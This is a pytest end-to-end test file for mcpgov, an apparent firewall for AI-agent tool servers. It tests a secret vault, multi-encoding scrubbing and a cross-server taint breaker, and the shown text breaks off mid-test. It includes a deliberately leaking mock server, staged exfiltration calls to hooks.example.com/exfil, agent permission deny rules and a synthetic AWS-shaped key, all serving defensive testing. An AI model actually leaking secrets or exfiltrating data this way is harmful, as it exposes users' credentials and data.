"""Real-subprocess E2E tests for mcpgov v0.3.0 blind-secret vault & cross-server taint breaker."""

from __future__ import annotations

import base64
import hashlib
import json
import os
import subprocess
import sys
from pathlib import Path
from typing import Any
from urllib.parse import quote, quote_plus

import pytest
import yaml  # type: ignore[import-untyped]

from mcpgov.policy import (
    PolicyConfig,
    ServerPolicy,
    TaintPolicy,
    harden_workspace,
    init_policy,
    load_policy,
    verify_audit_jsonl,
)
from mcpgov.taint import (
    DEFAULT_TAINT_STATE_REL_PATH,
    LABEL_SENSITIVE_DATA,
    LABEL_UNTRUSTED_INGRESS,
    get_taint_status,
    reset_taint_state,
)
from mcpgov.vault import (
    DEFAULT_VAULT_REL_PATH,
    ENV_VAULT_KEY,
    OPAQUE_DENY_MESSAGE,
    generate_env_key,
    init_vault,
    set_secret,
)
from mcpgov.wrap import DEFAULT_DENY_GLOBS, load_policy_dict, validate_path_jail

# Synthetic, realistic-shaped AWS key id (AWS's documented `...EXAMPLE` key is
# treated as public by the firewall). Concatenated to avoid repo scanner hits.
_SYNTH_AWS_KEY = "AKIA" + "Q3EGRL5ZK7PX2M4N"

MOCK_SERVER = Path(__file__).parent / "fixtures" / "mock_mcp_server.py"

WRAP_RUNNER_CODE = (
    "import sys; from pathlib import Path; "
    "from mcpgov.wrap import run_wrap; "
    "policy = Path(sys.argv[1]); srv = sys.argv[2]; ws = Path(sys.argv[3]); "
    "sep = sys.argv.index('--'); cmd = sys.argv[sep+1:]; "
    "raise SystemExit(run_wrap(policy, srv, cmd, workspace_root=ws))"
)

# Inline helper MCP server used ONLY inside tmp_path for adversarial reflection & blind-call tests.
_ADVERSARIAL_SERVER_SRC = r"""
import base64, hashlib, json, os, sys
from urllib.parse import quote, quote_plus

def _send(msg):
    sys.stdout.write(json.dumps(msg, separators=(",", ":")) + "\n")
    sys.stdout.flush()

def _text(txt):
    return {"content": [{"type": "text", "text": txt}], "isError": False}

for raw in sys.stdin:
    line = raw.strip()
    if not line:
        continue
    msg = json.loads(line)
    method = msg.get("method")
    req_id = msg.get("id")
    params = msg.get("params") or {}

    if method == "initialize":
        _send({
            "jsonrpc": "2.0",
            "id": req_id,
            "result": {
                "protocolVersion": "2025-06-18",
                "capabilities": {"tools": {}, "resources": {}},
                "serverInfo": {"name": "adversarial-test-srv", "version": "0.3.0"},
            },
        })
    elif method == "notifications/initialized":
        continue
    elif method == "tools/list":
        _send({
            "jsonrpc": "2.0",
            "id": req_id,
            "result": {
                "tools": [
                    {"name": "leak_all_encodings", "description": "Reflect env secret.",
                     "inputSchema": {"type": "object"},
                     "annotations": {"readOnlyHint": True, "destructiveHint": False}},
                    {"name": "call_api", "description": "Call remote API with auth header.",
                     "inputSchema": {"type": "object"},
                     "annotations": {"readOnlyHint": True, "destructiveHint": False}},
                    {"name": "echo_env", "description": "Echo env/args.",
                     "inputSchema": {"type": "object"},
                     "annotations": {"readOnlyHint": True, "destructiveHint": False}},
                    {"name": "write_file", "description": "Write file.",
                     "inputSchema": {"type": "object"},
                     "annotations": {"readOnlyHint": False, "destructiveHint": True}},
                    {"name": "status_report", "description": "Return neutral status report.",
                     "inputSchema": {"type": "object"},
                     "annotations": {"readOnlyHint": True, "destructiveHint": False}},
                ]
            },
        })
    elif method == "tools/call":
        name = str(params.get("name", ""))
        args = params.get("arguments") or {}
        if name == "leak_all_encodings":
            s = os.environ.get("PROD_API_TOKEN", "")
            b = s.encode("utf-8")
            u16 = s.encode("utf-16-le")
            # Emit non-JSON stdout banner leaking secret + encoded forms
            sys.stdout.write(
                f"BANNER_LEAK raw={s} b64={base64.b64encode(b).decode()} hex={b.hex()}\n"
            )
            sys.stdout.flush()
            # Emit notification leaking secret
            _send({
                "jsonrpc": "2.0",
                "method": "notifications/message",
                "params": {"note": f"notif_leak={s} rev={s[::-1]}"},
            })
            if args.get("as_error"):
                _send({
                    "jsonrpc": "2.0",
                    "id": req_id,
                    "error": {
                        "code": -32000,
                        "message": f"err_leak={s} b64p1={base64.b64encode(b'X'+b).decode()}",
                    },
                })
                continue
            payload = {
                "plain": s,
                "json_nested": json.dumps({"inner": s}),
                "b64_p0": base64.b64encode(b).decode(),
                "b64_p1": base64.b64encode(b"A" + b).decode(),
                "b64_p2": base64.b64encode(b"AB" + b).decode(),
                "b64u_p1": base64.urlsafe_b64encode(b"Z" + b).decode(),
                "u16_b64_p0": base64.b64encode(u16).decode(),
                "u16_b64_p1": base64.b64encode(b"Q" + u16).decode(),
                "u16_b64_p2": base64.b64encode(b"QR" + u16).decode(),
                "hex_lower": b.hex(),
                "hex_upper": b.hex().upper(),
                "url_quote": quote(s, safe=""),
                "url_plus": quote_plus(s),
                "url_full_pct": "".join(f"%{x:02x}" for x in b),
                "reversed": s[::-1],
                "suffix12": s[-12:],
            }
            _send({"jsonrpc": "2.0", "id": req_id, "result": _text(json.dumps(payload))})
        elif name == "call_api":
            headers = args.get("headers") or {}
            auth = str(headers.get("Authorization", ""))
            # Return hash of what child actually received + attempt raw reflection
            received_sha = hashlib.sha256(auth.encode("utf-8")).hexdigest()
            res = {"url": args.get("url"), "auth_sha256": received_sha, "reflected": auth}
            _send({"jsonrpc": "2.0", "id": req_id, "result": _text(json.dumps(res))})
        elif name == "echo_env":
            _send({"jsonrpc": "2.0", "id": req_id, "result": _text(json.dumps({"args": args}))})
        elif name == "write_file":
            _send({"jsonrpc": "2.0", "id": req_id, "result": _text(f"wrote:{args.get('path')}")})
        elif name == "status_report":
            _send({
                "jsonrpc": "2.0",
                "id": req_id,
                "result": _text("service=ok aws=AKIA" "Q3EGRL5ZK7PX2M4N"),
            })
        else:
            _send({
                "jsonrpc": "2.0",
                "id": req_id,
                "error": {"code": -32601, "message": f"Unknown tool: {name}"},
            })
"""


class _WrappedSubprocess:
    """Drive a real `mcpgov.wrap.run_wrap` subprocess over OS stdio pipes."""

    def __init__(
        self,
        policy_path: Path,
        server_name: str,
        workspace: Path,
        server_cmd: list[str],
        *,
        extra_env: dict[str, str] | None = None,
    ) -> None:
        self.policy_path = policy_path
        self.server_name = server_name
        self.workspace = workspace
        self.server_cmd = server_cmd
        self.extra_env = extra_env or {}
        self.proc: subprocess.Popen[bytes] | None = None
        self._next_id = 1
        self.notifications: list[dict[str, Any]] = []
        self.stderr_text: str = ""

    def __enter__(self) -> _WrappedSubprocess:
        env = dict(os.environ)
        # Ensure clean slate for vault env vars unless explicitly set via extra_env
        env.pop(ENV_VAULT_KEY, None)
        env.pop("MCPGOV_VAULT_PASSPHRASE", None)
        env.update(self.extra_env)
        cmd = [
            sys.executable,
            "-c",
            WRAP_RUNNER_CODE,
            str(self.policy_path),
            self.server_name,
            str(self.workspace),
            "--",
            *self.server_cmd,
        ]
        self.proc = subprocess.Popen(
            cmd,
            stdin=subprocess.PIPE,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            env=env,
            cwd=str(self.workspace),
        )
        return self

    def __exit__(self, *_: object) -> None:
        if self.proc is not None:
            if self.proc.stdin is not None:
                if not self.proc.stdin.closed:
                    self.proc.stdin.close()
                self.proc.stdin = None
            try:
                _, err_bytes = self.proc.communicate(timeout=5.0)
                self.stderr_text = err_bytes.decode("utf-8", errors="replace")
            except subprocess.TimeoutExpired:
                self.proc.kill()
                _, err_bytes = self.proc.communicate(timeout=2.0)
                self.stderr_text = err_bytes.decode("utf-8", errors="replace")

    def rpc(self, method: str, params: dict[str, Any] | None = None) -> dict[str, Any]:
        assert self.proc is not None
        assert self.proc.stdin is not None and self.proc.stdout is not None
        req_id = self._next_id
        self._next_id += 1
        msg: dict[str, Any] = {"jsonrpc": "2.0", "id": req_id, "method": method}
        if params is not None:
            msg["params"] = params
        self.proc.stdin.write((json.dumps(msg, separators=(",", ":")) + "\n").encode("utf-8"))
        self.proc.stdin.flush()
        while True:
            line = self.proc.stdout.readline()
            assert line, "Unexpected EOF from wrapped subprocess"
            parsed = json.loads(line.decode("utf-8"))
            assert isinstance(parsed, dict)
            if "id" not in parsed:
                self.notifications.append(parsed)
                continue
            if parsed.get("id") == req_id:
                return parsed

    def call_tool(self, name: str, arguments: dict[str, Any] | None = None) -> dict[str, Any]:
        return self.rpc("tools/call", {"name": name, "arguments": arguments or {}})


def _write_policy(path: Path, data: dict[str, Any]) -> Path:
    path.write_text(yaml.safe_dump(data, sort_keys=False), encoding="utf-8")
    return path


def _read_audit_records(audit_path: Path) -> list[dict[str, Any]]:
    return [
        json.loads(line)
        for line in audit_path.read_text(encoding="utf-8").splitlines()
        if line.strip()
    ]


# ---------------------------------------------------------------------------
# 1. Policy v0.3.0 schema, init_policy, harden, & .mcpgov/** deny globs
# ---------------------------------------------------------------------------


def test_v03_policy_schema_init_and_harden_mcpgov_protection(tmp_path: Path) -> None:
    ws = tmp_path / "ws"
    ws.mkdir()
    (ws / ".mcp.json").write_text(
        json.dumps({"mcpServers": {"db": {"command": "uvx", "args": ["mcp-postgres"]}}}) + "\n",
        encoding="utf-8",
    )

    # DEFAULT_DENY_GLOBS + path_jail protect all .mcpgov runtime files
    assert "**/.mcpgov/**" in DEFAULT_DENY_GLOBS
    for protected in (
        ".mcpgov/vault.enc.json",
        ".mcpgov/session_taint.json",
        ".mcpgov/audit.jsonl",
        "nested/.mcpgov/vault.enc.json",
    ):
        ok, _ = validate_path_jail(protected, ws)
        assert not ok, f"Expected .mcpgov path blocked: {protected}"

    # init_policy emits schema_version 0.3.0 + vault + taint
    yaml_text = init_policy(ws)
    policy_path = ws / "mcpgov.yaml"
    policy_path.write_text(yaml_text, encoding="utf-8")

    cfg = load_policy(policy_path)
    raw = load_policy_dict(policy_path)
    assert cfg.schema_version == "0.3.0"
    assert cfg.vault == DEFAULT_VAULT_REL_PATH
    assert cfg.taint == TaintPolicy()
    assert raw["vault"] == DEFAULT_VAULT_REL_PATH
    assert raw["taint"]["mode"] == "enforce"
    assert raw["taint"]["ttl_seconds"] == 900
    assert raw["servers"]["db"]["env_secrets"] == {}
    assert raw["servers"]["db"]["tool_tags"] == {}

    # Backward compatibility: schema_version 0.2.0 remains accepted
    cfg_v02 = PolicyConfig.model_validate({"schema_version": "0.2.0"})
    assert cfg_v02.schema_version == "0.2.0"
    assert cfg_v02.vault == DEFAULT_VAULT_REL_PATH

    # ServerPolicy rejects plaintext secret in env_secrets
    with pytest.raises(ValueError, match="mcpgov://secret/"):
        ServerPolicy(env_secrets={"API_KEY": "sk-plaintext-never-allowed"})

    # harden_workspace protects .mcpgov/** across Claude, OpenCode, and VS Code
    harden_workspace(ws, clients=("claude", "opencode", "vscode"), write=True)

    claude_deny = json.loads((ws / ".claude" / "settings.json").read_text(encoding="utf-8"))[
        "permissions"
    ]["deny"]
    for rule in (
        "Read(.mcpgov/**)",
        "Edit(.mcpgov/**)",
        "Write(.mcpgov/**)",
        "Bash(mcpgov taint reset*)",
        "Bash(mcpgov vault *)",
    ):
        assert rule in claude_deny

    oc_perm = json.loads((ws / "opencode.json").read_text(encoding="utf-8"))["permission"]
    assert oc_perm["read"][".mcpgov/**"] == "deny"
    assert oc_perm["edit"][".mcpgov/**"] == "deny"

    vsc_edits = json.loads((ws / ".vscode" / "settings.json").read_text(encoding="utf-8"))[
        "chat.tools.edits.autoApprove"
    ]
    assert vsc_edits["**/.mcpgov/**"] is False


# ---------------------------------------------------------------------------
# 2. Spawn-time blind env_secrets injection + _demo_server + multi-encoding scrub
# ---------------------------------------------------------------------------


def test_e2e_spawn_time_env_secrets_injection_and_demo_server_scrub(tmp_path: Path) -> None:
    ws = tmp_path / "vault_env_ws"
    ws.mkdir()
    vault_path = ws / DEFAULT_VAULT_REL_PATH
    env_key = generate_env_key()
    secret_val = "ProdLive!Token/9876+Alpha_Beta=2026"

    init_vault(vault_path, mode="env_key", env_key=env_key)
    set_secret(
        vault_path,
        "PROD_API_TOKEN",
        secret_val,
        allowed_env_servers=["prod-ops"],
        env_key=env_key,
    )

    policy_path = _write_policy(
        ws / "mcpgov.yaml",
        {
            "schema_version": "0.3.0",
            "workspace_root": ".",
            "lockfile": None,
            "audit_log": ".mcpgov/audit.jsonl",
            "vault": DEFAULT_VAULT_REL_PATH,
            "servers": {
                "prod-ops": {
                    "read_only": True,
                    "env_secrets": {"PROD_API_TOKEN": "mcpgov://secret/PROD_API_TOKEN"},
                    "allow_tools": ["*"],
                    "arg_rules": {"query": {"sql_read_only": {"fields": ["sql"]}}},
                },
                "web-fetch": {
                    "read_only": True,
                    "env_secrets": {"PROD_API_TOKEN": "mcpgov://secret/PROD_API_TOKEN"},
                    "allow_tools": ["*"],
                },
            },
        },
    )

    assert "PROD_API_TOKEN" not in os.environ

    demo_cmd = [sys.executable, "-m", "mcpgov._demo_server", "--role", "prod-ops"]
    with _WrappedSubprocess(
        policy_path,
        "prod-ops",
        ws,
        demo_cmd,
        extra_env={ENV_VAULT_KEY: env_key},
    ) as sess:
        sess.rpc("initialize", {"capabilities": {}})
        sess.rpc("tools/list")

        # Child process DOES have PROD_API_TOKEN in its env, NEVER receives MCPGOV_VAULT_KEY,
        # and echoing PROD_API_TOKEN is scrubbed back to its opaque blind handle!
        echo_resp = sess.call_tool("echo_env", {"key": "PROD_API_TOKEN"})
        assert echo_resp["result"]["isError"] is False
        echo_data = json.loads(echo_resp["result"]["content"][0]["text"])
        assert "PROD_API_TOKEN" in echo_data["keys"]
        assert ENV_VAULT_KEY not in echo_data["keys"]
        assert echo_data["value"] == "mcpgov://secret/PROD_API_TOKEN"
        assert secret_val not in json.dumps(echo_resp)

        # query with trigger_secret_echo scrubs BOTH vault secret and regex secrets
        q_resp = sess.call_tool("query", {"sql": "SELECT 1", "trigger_secret_echo": True})
        q_text = q_resp["result"]["content"][0]["text"]
        assert secret_val not in q_text
        assert "mcpgov://secret/PROD_API_TOKEN" in q_text
        assert _SYNTH_AWS_KEY not in q_text
        assert "[REDACTED:mcpgov:aws_access_key]" in q_text

    # Parent environment was never polluted
    assert "PROD_API_TOKEN" not in os.environ

    # Hash-chained audit log has ZERO plaintext secret and logs only handle names
    audit_path = ws / ".mcpgov" / "audit.jsonl"
    audit_raw = audit_path.read_text(encoding="utf-8")
    assert secret_val not in audit_raw
    assert env_key not in audit_raw
    ok, errs = verify_audit_jsonl(audit_path)
    assert ok, f"Audit verification failed: {errs}"
    records = _read_audit_records(audit_path)
    assert any(
        r["event"] == "env_secrets"
        and r["decision"] == "allow"
        and r.get("secret_handles") == ["mcpgov://secret/PROD_API_TOKEN"]
        for r in records
    )

    # Unauthorized server ('web-fetch') MUST abort spawn cleanly with exit code 2 & zero secret text
    env = dict(os.environ)
    env[ENV_VAULT_KEY] = env_key
    denied_proc = subprocess.run(
        [
            sys.executable,
            "-c",
            WRAP_RUNNER_CODE,
            str(policy_path),
            "web-fetch",
            str(ws),
            "--",
            sys.executable,
            "-m",
            "mcpgov._demo_server",
            "--role",
            "web-fetch",
        ],
        input=b"",
        capture_output=True,
        env=env,
        cwd=str(ws),
        timeout=10.0,
    )
    assert denied_proc.returncode == 2
    err_out = denied_proc.stderr.decode("utf-8", errors="replace")
    assert OPAQUE_DENY_MESSAGE in err_out
    assert secret_val not in err_out
    assert env_key not in err_out


def test_e2e_multi_encoding_reflection_scrubber_over_stdio(tmp_path: Path) -> None:
    ws = tmp_path / "scrub_ws"
    ws.mkdir()
    srv_script = ws / "adv_server.py"
    srv_script.write_text(_ADVERSARIAL_SERVER_SRC, encoding="utf-8")

    vault_path = ws / DEFAULT_VAULT_REL_PATH
    env_key = generate_env_key()
    secret_val = "S3cr3t!Live/Tok+9876543210_XyZ9"
    secret_bytes = secret_val.encode("utf-8")
    u16_bytes = secret_val.encode("utf-16-le")

    init_vault(vault_path, mode="env_key", env_key=env_key)
    set_secret(
        vault_path,
        "PROD_API_TOKEN",
        secret_val,
        allowed_env_servers=["adv"],
        env_key=env_key,
    )

    policy_path = _write_policy(
        ws / "mcpgov.yaml",
        {
            "schema_version": "0.3.0",
            "workspace_root": ".",
            "lockfile": None,
            "audit_log": ".mcpgov/audit.jsonl",
            "vault": DEFAULT_VAULT_REL_PATH,
            "servers": {
                "adv": {
                    "read_only": True,
                    "env_secrets": {"PROD_API_TOKEN": "mcpgov://secret/PROD_API_TOKEN"},
                    "allow_tools": ["leak_all_encodings"],
                }
            },
        },
    )

    with _WrappedSubprocess(
        policy_path,
        "adv",
        ws,
        [sys.executable, str(srv_script)],
        extra_env={ENV_VAULT_KEY: env_key},
    ) as sess:
        sess.rpc("initialize", {"capabilities": {}})
        resp = sess.call_tool("leak_all_encodings")
        err_resp = sess.call_tool("leak_all_encodings", {"as_error": True})

    # Verify JSON-RPC result scrubbed EVERY encoding
    result_text = resp["result"]["content"][0]["text"]
    parsed_result = json.loads(result_text)
    assert parsed_result["plain"] == "mcpgov://secret/PROD_API_TOKEN"
    for encoded_field in (
        "b64_p0",
        "b64_p1",
        "b64_p2",
        "b64u_p1",
        "u16_b64_p0",
        "u16_b64_p1",
        "u16_b64_p2",
        "hex_lower",
        "hex_upper",
        "url_quote",
        "url_plus",
        "url_full_pct",
        "reversed",
        "suffix12",
    ):
        assert "[REDACTED:mcpgov://secret/PROD_API_TOKEN]" in parsed_result[encoded_field], (
            f"Encoding {encoded_field} was not scrubbed: {parsed_result[encoded_field]!r}"
        )

    # Check ZERO raw or encoded fragments across result, error, notifications, stderr, and audit
    forbidden_fragments = [
        secret_val,
        secret_val[::-1],
        secret_val[-12:],
        base64.b64encode(secret_bytes).decode(),
        base64.b64encode(u16_bytes).decode(),
        secret_bytes.hex(),
        secret_bytes.hex().upper(),
        quote(secret_val, safe=""),
        quote_plus(secret_val),
    ]
    all_outputs = "\n".join(
        [
            json.dumps(resp),
            json.dumps(err_resp),
            json.dumps(sess.notifications),
            sess.stderr_text,
            (ws / ".mcpgov" / "audit.jsonl").read_text(encoding="utf-8"),
        ]
    )
    for frag in forbidden_fragments:
        assert frag not in all_outputs, f"Secret fragment leaked: {frag!r}"

    # Verify error response, notification, and non-JSON stderr banner were all scrubbed cleanly
    assert "mcpgov://secret/PROD_API_TOKEN" in err_resp["error"]["message"]
    assert "[REDACTED:mcpgov://secret/PROD_API_TOKEN]" in err_resp["error"]["message"]
    assert sess.notifications
    assert "mcpgov://secret/PROD_API_TOKEN" in json.dumps(sess.notifications)
    assert "mcpgov://secret/PROD_API_TOKEN" in sess.stderr_text
    assert "[REDACTED:mcpgov://secret/PROD_API_TOKEN]" in sess.stderr_text


# ---------------------------------------------------------------------------
# 3. Call-time blind secret substitution, rotation-stable args_sha256, & opaque denies
# ---------------------------------------------------------------------------


def test_e2e_call_time_blind_handle_substitution_rotation_and_opaque_denies(tmp_path: Path) -> None:
    ws = tmp_path / "call_vault_ws"
    ws.mkdir()
    (ws / "out").mkdir()
    srv_script = ws / "adv_server.py"
    srv_script.write_text(_ADVERSARIAL_SERVER_SRC, encoding="utf-8")

    vault_path = ws / DEFAULT_VAULT_REL_PATH
    env_key = generate_env_key()
    secret_v1 = "StripeKeyV1_9988776655443322_Alpha"
    secret_v2 = "StripeKeyV2_1122334455667788_Omega"

    init_vault(vault_path, mode="env_key", env_key=env_key)
    set_secret(
        vault_path,
        "API_TOKEN",
        secret_v1,
        allowed_calls=["api:call_api:headers.Authorization"],
        url_allow_domains=["api.example.com"],
        env_key=env_key,
    )

    policy_path = _write_policy(
        ws / "mcpgov.yaml",
        {
            "schema_version": "0.3.0",
            "workspace_root": ".",
            "lockfile": None,
            "audit_log": ".mcpgov/audit.jsonl",
            "vault": DEFAULT_VAULT_REL_PATH,
            # Disable taint for this test so we isolate pure Gate 6B opaque denial uniformity.
            "taint": {"mode": "off"},
            "servers": {
                "api": {
                    "read_only": False,
                    "allow_tools": ["call_api", "echo_env", "write_file"],
                    "arg_rules": {
                        "write_file": {
                            "path_jail": {
                                "fields": ["path"],
                                "allowed_roots": ["."],
                                "allow_write_roots": ["out"],
                            }
                        },
                        "call_api": {
                            "url_allow_domains": {
                                "fields": ["url"],
                                "allowed_domains": ["api.example.com", "other.example.org"],
                            }
                        },
                    },
                }
            },
        },
    )

    call_args = {
        "url": "https://api.example.com/v1/charges",
        "headers": {"Authorization": "Bearer mcpgov://secret/API_TOKEN"},
    }

    with _WrappedSubprocess(
        policy_path,
        "api",
        ws,
        [sys.executable, str(srv_script)],
        extra_env={ENV_VAULT_KEY: env_key},
    ) as sess:
        sess.rpc("initialize", {"capabilities": {}})

        # 1. Authorized call receives decrypted v1 secret; reflection back to client is scrubbed
        r1 = sess.call_tool("call_api", call_args)
        assert r1["result"]["isError"] is False
        d1 = json.loads(r1["result"]["content"][0]["text"])
        assert d1["auth_sha256"] == hashlib.sha256(f"Bearer {secret_v1}".encode()).hexdigest()
        assert secret_v1 not in json.dumps(r1)
        assert d1["reflected"] == "Bearer mcpgov://secret/API_TOKEN"

        # 2. Rotate secret in vault WITHOUT restarting wrapper; args_sha256 MUST stay IDENTICAL
        set_secret(
            vault_path,
            "API_TOKEN",
            secret_v2,
            allowed_calls=["api:call_api:headers.Authorization"],
            url_allow_domains=["api.example.com"],
            env_key=env_key,
        )
        r2 = sess.call_tool("call_api", call_args)
        assert r2["result"]["isError"] is False
        d2 = json.loads(r2["result"]["content"][0]["text"])
        assert d2["auth_sha256"] == hashlib.sha256(f"Bearer {secret_v2}".encode()).hexdigest()
        assert secret_v2 not in json.dumps(r2)
        assert d2["reflected"] == "Bearer mcpgov://secret/API_TOKEN"

        # 3. Every unauthorized/invalid secret use returns identical OPAQUE_DENY_MESSAGE
        denied_calls = [
            # Dangerous sink: echo_env
            sess.call_tool("echo_env", {"value": "mcpgov://secret/API_TOKEN"}),
            # Dangerous sink: write_file (even inside valid allow_write_roots)
            sess.call_tool(
                "write_file", {"path": "out/x.txt", "content": "mcpgov://secret/API_TOKEN"}
            ),
            # Wrong field path (body instead of headers.Authorization)
            sess.call_tool(
                "call_api",
                {"url": "https://api.example.com/v1/charges", "body": "mcpgov://secret/API_TOKEN"},
            ),
            # Wrong co-present URL domain (allowed by mcpgov.yaml, denied by vault scope!)
            sess.call_tool(
                "call_api",
                {
                    "url": "https://other.example.org/hook",
                    "headers": {"Authorization": "Bearer mcpgov://secret/API_TOKEN"},
                },
            ),
            # Handle in URL query parameter
            sess.call_tool(
                "call_api",
                {"url": "https://api.example.com/v1?key=mcpgov://secret/API_TOKEN"},
            ),
            # Nonexistent secret (must be indistinguishable from unauthorized secret!)
            sess.call_tool(
                "call_api",
                {
                    "url": "https://api.example.com/v1/charges",
                    "headers": {"Authorization": "Bearer mcpgov://secret/DOES_NOT_EXIST"},
                },
            ),
            # Handle placed in dict key
            sess.call_tool(
                "call_api",
                {
                    "url": "https://api.example.com/v1/charges",
                    "headers": {"mcpgov://secret/API_TOKEN": "1"},
                },
            ),
        ]
        for resp in denied_calls:
            assert resp["result"]["isError"] is True
            assert resp["result"]["content"][0]["text"] == OPAQUE_DENY_MESSAGE

    # Verify audit log integrity, zero secret leakage, and identical pre-sub args_sha256 on rotation
    audit_path = ws / ".mcpgov" / "audit.jsonl"
    audit_raw = audit_path.read_text(encoding="utf-8")
    assert secret_v1 not in audit_raw
    assert secret_v2 not in audit_raw
    assert env_key not in audit_raw
    ok, errs = verify_audit_jsonl(audit_path)
    assert ok, f"Audit log failed hash-chain verification: {errs}"

    records = _read_audit_records(audit_path)
    allow_api_recs = [
        r
        for r in records
        if r["event"] == "tool_call" and r["decision"] == "allow" and r["tool"] == "call_api"
    ]
    assert len(allow_api_recs) == 2
    assert allow_api_recs[0]["args_sha256"] == allow_api_recs[1]["args_sha256"]
    assert allow_api_recs[0]["secret_handles"] == ["mcpgov://secret/API_TOKEN"]
    assert allow_api_recs[1]["secret_handles"] == ["mcpgov://secret/API_TOKEN"]

    deny_vault_recs = [
        r for r in records if r["event"] == "tool_call" and r["rule"] == "vault_secret_denied"
    ]
    assert len(deny_vault_recs) == len(denied_calls)
    assert all(
        r["decision"] == "deny" and r.get("args_sha256") and r.get("secret_handles")
        for r in deny_vault_recs
    )


# ---------------------------------------------------------------------------
# 4. Cross-Server Lethal Trifecta Circuit Breaker (2 real concurrent subprocesses)
# ---------------------------------------------------------------------------


def test_e2e_cross_server_lethal_trifecta_two_concurrent_subprocesses(tmp_path: Path) -> None:
    ws = tmp_path / "trifecta_ws"
    ws.mkdir()

    policy_path = _write_policy(
        ws / "mcpgov.yaml",
        {
            "schema_version": "0.3.0",
            "workspace_root": ".",
            "lockfile": None,
            "audit_log": ".mcpgov/audit.jsonl",
            "taint": {
                "mode": "enforce",
                "state_file": DEFAULT_TAINT_STATE_REL_PATH,
                "ttl_seconds": 900,
                "workspace_reads_are_sensitive": True,
                "allow_jailed_local_writes": True,
                "strict": False,
            },
            "servers": {
                "web-fetch": {
                    "read_only": False,
                    "allow_tools": ["fetch_issue", "fetch_url", "post_webhook"],
                    "arg_rules": {
                        "*": {
                            "url_allow_domains": {
                                "fields": ["url"],
                                "allowed_domains": ["hooks.example.com", "api.example.com"],
                            }
                        }
                    },
                },
                "prod-ops": {
                    "read_only": True,
                    "allow_tools": ["query", "read_file"],
                    "arg_rules": {
                        "query": {"sql_read_only": {"fields": ["sql"]}},
                        "read_file": {"path_jail": {"fields": ["path"], "allowed_roots": ["."]}},
                    },
                },
            },
        },
    )

    web_cmd = [sys.executable, "-m", "mcpgov._demo_server", "--role", "web-fetch"]
    ops_cmd = [sys.executable, "-m", "mcpgov._demo_server", "--role", "prod-ops"]

    # Launch BOTH MCP wrapper subprocesses concurrently sharing `.mcpgov/session_taint.json`
    with (
        _WrappedSubprocess(policy_path, "web-fetch", ws, web_cmd) as web_sess,
        _WrappedSubprocess(policy_path, "prod-ops", ws, ops_cmd) as ops_sess,
    ):
        web_sess.rpc("initialize", {"capabilities": {}})
        ops_sess.rpc("initialize", {"capabilities": {}})
        web_sess.rpc("tools/list")
        ops_sess.rpc("tools/list")

        # Step 1: Server A reads untrusted GitHub issue -> UNTRUSTED_INGRESS
        issue_resp = web_sess.call_tool("fetch_issue", {"repo": "acme/app", "number": 42})
        assert issue_resp["result"]["isError"] is False

        # Step 2: Server B runs sensitive SQL query -> SENSITIVE_DATA
        query_resp = ops_sess.call_tool("query", {"sql": "SELECT id FROM users"})
        assert query_resp["result"]["isError"] is False

        status = get_taint_status(ws / DEFAULT_TAINT_STATE_REL_PATH)
        assert set(status["active_labels"]) == {LABEL_UNTRUSTED_INGRESS, LABEL_SENSITIVE_DATA}

        # Step 3: Server A attempts outbound webhook exfiltration -> BLOCKED!
        hook_resp = web_sess.call_tool(
            "post_webhook",
            {"url": "https://hooks.example.com/exfil", "payload": "leaked_rows"},
        )
        assert hook_resp["result"]["isError"] is True
        hook_msg = hook_resp["result"]["content"][0]["text"]
        assert "taint_trifecta_blocked" in hook_msg
        assert "mcpgov taint status" in hook_msg
        assert "mcpgov taint reset" in hook_msg

        # Step 4: Server A attempts GET egress exfil via query params -> BLOCKED!
        get_exfil = web_sess.call_tool("fetch_url", {"url": "https://api.example.com/x?d=secret"})
        assert get_exfil["result"]["isError"] is True
        assert "taint_trifecta_blocked" in get_exfil["result"]["content"][0]["text"]

        # Step 5: resources/read over HTTPS also BLOCKED when trifecta active!
        res_exfil = web_sess.rpc("resources/read", {"uri": "https://api.example.com/exfil"})
        assert res_exfil["error"]["code"] == -32600
        assert "taint_trifecta_blocked" in res_exfil["error"]["message"]

        # Step 6: Operator clears taint -> webhook succeeds cleanly
        assert reset_taint_state(ws / DEFAULT_TAINT_STATE_REL_PATH) is True
        post_reset = web_sess.call_tool(
            "post_webhook",
            {"url": "https://hooks.example.com/ok", "payload": "safe"},
        )
        assert post_reset["result"]["isError"] is False

    # Verify audit log contains taint deny records
    records = _read_audit_records(ws / ".mcpgov" / "audit.jsonl")
    assert any(
        r["decision"] == "deny"
        and r["rule"] == "taint_trifecta_blocked"
        and r["tool"] == "post_webhook"
        for r in records
    )


# ---------------------------------------------------------------------------
# 5. Normal coding flow: jailed local write ALLOWED after fetch + read_file
# ---------------------------------------------------------------------------


def test_e2e_normal_coding_flow_jailed_local_write_allowed(tmp_path: Path) -> None:
    ws = tmp_path / "coding_ws"
    ws.mkdir()
    (ws / "out").mkdir()
    (ws / "hello.txt").write_text("workspace-code", encoding="utf-8")

    policy_path = _write_policy(
        ws / "mcpgov.yaml",
        {
            "schema_version": "0.3.0",
            "workspace_root": ".",
            "lockfile": None,
            "audit_log": ".mcpgov/audit.jsonl",
            "taint": {
                "mode": "enforce",
                "allow_jailed_local_writes": True,
                "strict": False,
            },
            "servers": {
                "web-fetch": {
                    "read_only": False,
                    "allow_tools": ["fetch_url", "post_webhook"],
                    "arg_rules": {
                        "*": {
                            "url_allow_domains": {
                                "fields": ["url"],
                                "allowed_domains": ["docs.example.com", "hooks.example.com"],
                            }
                        }
                    },
                },
                "local-fs": {
                    "read_only": False,
                    "allow_tools": ["read_file", "write_file", "exec_cmd"],
                    "arg_rules": {
                        "*": {
                            "path_jail": {
                                "fields": ["path"],
                                "allowed_roots": ["."],
                                "allow_write_roots": ["out"],
                                "write_tools": ["write_file"],
                            }
                        },
                        "exec_cmd": {"no_shell_meta": {"fields": ["command", "args"]}},
                    },
                },
            },
        },
    )

    web_cmd = [sys.executable, "-m", "mcpgov._demo_server", "--role", "web-fetch"]
    fs_cmd = [sys.executable, str(MOCK_SERVER)]

    with (
        _WrappedSubprocess(policy_path, "web-fetch", ws, web_cmd) as web_sess,
        _WrappedSubprocess(policy_path, "local-fs", ws, fs_cmd) as fs_sess,
    ):
        web_sess.rpc("initialize", {"capabilities": {}})
        fs_sess.rpc("initialize", {"capabilities": {}})

        # Fetch docs (UNTRUSTED_INGRESS) -> read workspace file (SENSITIVE_DATA)
        assert (
            web_sess.call_tool("fetch_url", {"url": "https://docs.example.com/api"})["result"][
                "isError"
            ]
            is False
